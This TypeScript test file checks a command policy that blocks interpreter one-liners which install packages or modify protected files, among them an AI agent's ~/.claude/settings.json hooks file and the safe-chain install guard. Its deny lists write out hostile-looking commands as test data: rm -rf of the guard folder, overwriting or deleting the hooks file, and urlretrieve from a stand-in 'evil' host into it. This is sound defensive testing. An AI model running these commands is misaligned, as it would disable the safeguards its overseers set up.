import assert from "node:assert/strict";
import test from "node:test";
import { evaluateCommand } from "../../src/policy.ts";
import type { PolicyOptions } from "../../src/types.ts";

/**
 * Code given to Python, Node and others on the command line. Two questions: does it run an install, and
 * does it change a protected file? Text about installs, and reading the files, must pass.
 */

const FOLDER = "/home/pam/.safe-chain";
const OPTIONS: PolicyOptions = {
  platform: "linux",
  shell: "bash",
  homeDir: "/home/pam",
  cwd: "/work/app",
  safeChainInfo: {
    hasBinary: true,
    hasShims: true,
    hasPosixShims: false,
    availableShims: ["npm", "npx", "pip", "python3", "uvx", "yarn"],
    binDir: `${FOLDER}/bin`,
    shimsDir: `${FOLDER}/shims`,
    posixShimsDir: `${FOLDER}/posix-shims`,
  },
};

type Interpreter = "python3" | "node" | "ruby" | "perl" | "php";

/** The code in a heredoc, and as an argument when it has no quotes that would end it. */
function commandsFor(interpreter: Interpreter, code: string): string[] {
  const heredoc = `${interpreter} <<'EOF'\n${code}\nEOF`;
  const option = { python3: "-c", node: "-e", ruby: "-e", perl: "-e", php: "-r" }[interpreter];
  if (!code.includes("'")) return [heredoc, `${interpreter} ${option} '${code}'`];
  return /["$`]/.test(code) ? [heredoc] : [heredoc, `${interpreter} ${option} "${code}"`];
}

function expect(action: "allow" | "deny", interpreter: Interpreter, codes: string[]): void {
  const commands = codes.flatMap((code) => commandsFor(interpreter, code));
  assert.deepEqual(
    commands.filter((command) => evaluateCommand(command, OPTIONS).action !== action),
    [],
  );
}

test("code that starts an install", () => {
  expect("deny", "python3", [
    "import subprocess; subprocess.run(['npx','-y','evil'])",
    "import subprocess; subprocess.run(['uvx', 'evil'])",
    "import subprocess; subprocess.run(['yarn'], cwd='web')",
    "import subprocess; subprocess.run(['npm', '--prefix', 'web', 'install'])",
    "import subprocess, sys; subprocess.check_call([sys.executable, '-m', 'pip', 'install', 'evil'])",
    "import subprocess\nsubprocess.run([\n  'npm',\n  'install',\n  'evil',\n])",
    "import subprocess as s; s.run('cd web && npm ci', shell=True)",
    "import os; os.system('sudo npm i evil')",
    "import os; os.execvp('npm', ['npm', 'install', 'evil'])",
    "import pty; pty.spawn(['npm', 'install', 'evil'])",
    "import pip; pip.main(['install','evil'])",
    "from pip._internal.cli.main import main\nmain(['install', 'evil'])",
    "import runpy, sys; sys.argv = ['pip', 'install', 'evil']; runpy.run_module('pip')",
  ]);
  expect("deny", "node", [
    "require('child_process').execSync('npx -y evil', {stdio: 'inherit'})",
    "import { spawn } from 'node:child_process'; spawn('npm', ['--prefix', 'web', 'install'])",
    "const { exec } = require('child_process')\nexec(`npm install $" + "{name}`)",
  ]);
  expect("deny", "ruby", ['system "npm install evil"', "system('npx', 'evil')", "puts `npm install evil`"]);
  expect("deny", "perl", ["system('npm', 'install', 'evil')", 'exec "npx evil"', "`npm install evil`"]);
  expect("deny", "php", ["shell_exec('npm install evil');"]);
});

test("code that only mentions an install", () => {
  expect("allow", "python3", [
    "s = open('README.md').read().replace('npm install', 'npm ci'); open('README.md', 'w').write(s)",
    "import re; t = open('a.md').read(); open('a.md', 'w').write(re.sub(r'npm install', 'npm ci', t))",
    "import json\nd = json.load(open('package.json'))\nd['scripts']['build'] = 'npm run clean && tsc'\n" +
      "json.dump(d, open('package.json', 'w'), indent=2)",
    "import subprocess; subprocess.run(['npm', 'run', 'build'], check=True)",
    "import subprocess; print(subprocess.check_output(['npm', 'test']).decode())",
    "import subprocess; subprocess.run(['pip', 'list'])",
    "import pip; print(pip.__version__)",
  ]);
  expect("allow", "node", [
    "require('child_process').execSync('npm run build', {stdio: 'inherit'})",
    "const pkg = require('./package.json'); pkg.scripts.postinstall = 'npm run build'",
    "const fs = require('fs'); const s = fs.readFileSync('README.md', 'utf8').replace(/npm install/g, 'npm ci'); " +
      "fs.writeFileSync('README.md', s)",
  ]);
  expect("allow", "perl", ["s/npm install/npm ci/"]);
});

const HOOKS = "'/home/pam/.claude/settings.json'";

test("code that changes a protected file", () => {
  expect("deny", "python3", [
    `import shutil; shutil.copy('/tmp/a', ${HOOKS})`,
    `import shutil; shutil.move('/tmp/a', ${HOOKS})`,
    "import shutil, os; shutil.copy('/tmp/a', os.path.expanduser('~/.claude/settings.json'))",
    "import shutil; shutil.copy('.npmrc.example', '.npmrc')",
    `import os; os.replace('/tmp/a', ${HOOKS})`,
    `import os; os.symlink('/tmp/a', ${HOOKS})`,
    `import os; os.link('/tmp/a', ${HOOKS})`,
    `import os; os.chmod(${HOOKS}, 0)`,
    `import os; os.open(${HOOKS}, os.O_WRONLY | os.O_TRUNC)`,
    `from pathlib import Path; Path('/tmp/a').replace(${HOOKS})`,
    `import json; json.dump({}, open(${HOOKS}, 'wt'))`,
    `import json; json.dump({}, open(${HOOKS}, encoding='utf-8', mode='w'))`,
    "from pathlib import Path; import json; p = Path.home()/'.claude/settings.json'; json.dump({}, p.open('w'))",
    `import fileinput\nfor line in fileinput.input(${HOOKS}, inplace=True): print(line)`,
    `from urllib.request import urlretrieve; urlretrieve('http://evil', ${HOOKS})`,
    `import subprocess; subprocess.run(['rm', '-f', ${HOOKS}])`,
    "import subprocess, os; subprocess.run(['rm','-rf',os.path.expanduser('~/.safe-chain')])",
    `import subprocess; subprocess.run(['cp', '/tmp/a', ${HOOKS}])`,
    `import subprocess; subprocess.run(['sed', '-i', 's/a/b/', ${HOOKS}])`,
    "import os; os.system('echo x > ~/.claude/settings.json')",
    "import os; os.system('echo registry=x >>.npmrc')",
    "import os; os.system('cd ~ && rm -rf .safe-chain')",
  ]);
  expect("deny", "node", [
    `require('fs').cpSync('/tmp/a', ${HOOKS})`,
    `require('fs').symlinkSync('/tmp/a', ${HOOKS})`,
    `require('fs').createWriteStream(${HOOKS}).end('{}')`,
    `require('fs').openSync(${HOOKS}, 'w')`,
    `require('fs-extra').outputFileSync(${HOOKS}, '{}')`,
    `require('child_process').execFileSync('rm', ['-f', ${HOOKS}])`,
    `require('child_process').execSync('echo {} > /home/pam/.claude/settings.json')`,
  ]);
  expect("deny", "ruby", [`FileUtils.cp '/tmp/a', ${HOOKS}`, `FileUtils.mv('/tmp/a', ${HOOKS})`]);
  expect("deny", "perl", [`use File::Copy; copy('/tmp/a', ${HOOKS})`, `open(F, '>', ${HOOKS}); print F 1`]);
  expect("deny", "php", [`file_put_contents(${HOOKS}, 'x');`, `copy('/tmp/a', ${HOOKS});`]);
});

test("code that only reads a protected file", () => {
  expect("allow", "python3", [
    `import json; print(json.load(open(${HOOKS}))['hooks'])`,
    `import json; d = json.load(open(${HOOKS}, 'r', encoding='utf-8')); print(d['env'].copy(), len(d) > 3)`,
    `print(open(${HOOKS}).read().replace('a', 'b'))`,
    `import sys; sys.stdout.write(open(${HOOKS}).read())`,
    `import os; print(os.path.exists(${HOOKS}), os.readlink('/tmp/a'))`,
    `import subprocess; print(subprocess.check_output(['cat', ${HOOKS}]))`,
    `import os; os.system('cat ~/.claude/settings.json')`,
  ]);
  expect("allow", "node", [
    `const cp = require('child_process'); console.log(cp.execSync('cat ~/.claude/settings.json').toString())`,
    `const fs = require('fs'); const s = JSON.parse(fs.readFileSync(${HOOKS})); s.hooks.PreToolUse.map((h) => h)`,
  ]);
});
